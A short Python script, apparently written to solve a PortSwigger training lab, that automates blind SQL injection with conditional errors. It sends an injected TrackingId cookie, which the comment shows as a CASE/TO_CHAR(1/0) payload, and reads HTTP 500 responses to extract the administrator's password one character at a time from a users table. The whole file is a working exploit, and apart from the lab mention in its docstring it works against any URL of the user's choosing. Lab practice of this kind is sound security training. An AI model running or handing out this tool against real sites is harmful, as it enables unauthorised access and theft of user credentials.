"""
Blind SQLi brute-force tool for PortSwigger Lab 12
(Blind SQL injection with conditional errors, Oracle-style).

Condition is TRUE when the response is an HTTP 500 (the CASE/TO_CHAR(1/0)
trick forces a divide-by-zero error on a true condition).
"""
import requests
import string

CHARSET = string.ascii_lowercase + string.digits


def main():
    url = input("Input URL: ").strip()
    template = input(
        "Input cookie template "
        "(use {i} for position and {char} for the tested char): "
    ).strip()
    # Example:
    # XYZABCDEFG'||(SELECT CASE WHEN SUBSTR(password,{i},1)='{char}' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'

    session = requests.Session()
    password = ""

    print("Brute forcing...")
    for i in range(1, 50):
        found = False
        for char in CHARSET:
            cookies = {"TrackingId": template.format(i=i, char=char)}
            response = session.get(url, cookies=cookies, timeout=10)

            if response.status_code == 500:
                password += char
                print(f"[{i}] found '{char}' -> password so far: {password}")
                found = True
                break

        if not found:
            print("No more characters matched. Done.")
            break

    print(f"\nPassword = {password}")


if __name__ == "__main__":
    main()
